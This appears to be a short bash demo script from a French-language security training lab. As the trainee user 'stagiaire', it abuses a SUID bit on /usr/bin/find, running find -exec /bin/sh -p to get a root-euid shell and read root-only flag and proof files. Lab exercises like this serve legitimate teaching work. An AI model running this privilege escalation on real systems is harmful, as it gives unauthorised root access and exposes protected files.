#!/bin/bash
# Capture 02 — voie 1 : bit SUID sur /usr/bin/find.
set -uo pipefail
printf '\033[?25l'
echo
echo
echo '=== 12-562 · Voie 1 : SUID find -> euid root ==='
runuser -u stagiaire -- bash -s <<'STAG' 2>&1
cd /tmp
echo "Avant   : $(id)"
echo "Binaire : $(ls -l /usr/bin/find | awk '{print $1, $3, $4, $9}')"
echo
echo 'Commande : /usr/bin/find . -maxdepth 0 -exec /bin/sh -p -c ... \;'
/usr/bin/find . -maxdepth 0 -exec /bin/sh -p -c '
  echo "Shell   : $(id)"
  echo "Drapeau : $(cat /root/flag-soc.txt)"
  echo "Preuve  : $(cat /root/preuve-suid-find.txt)"
' \;
STAG
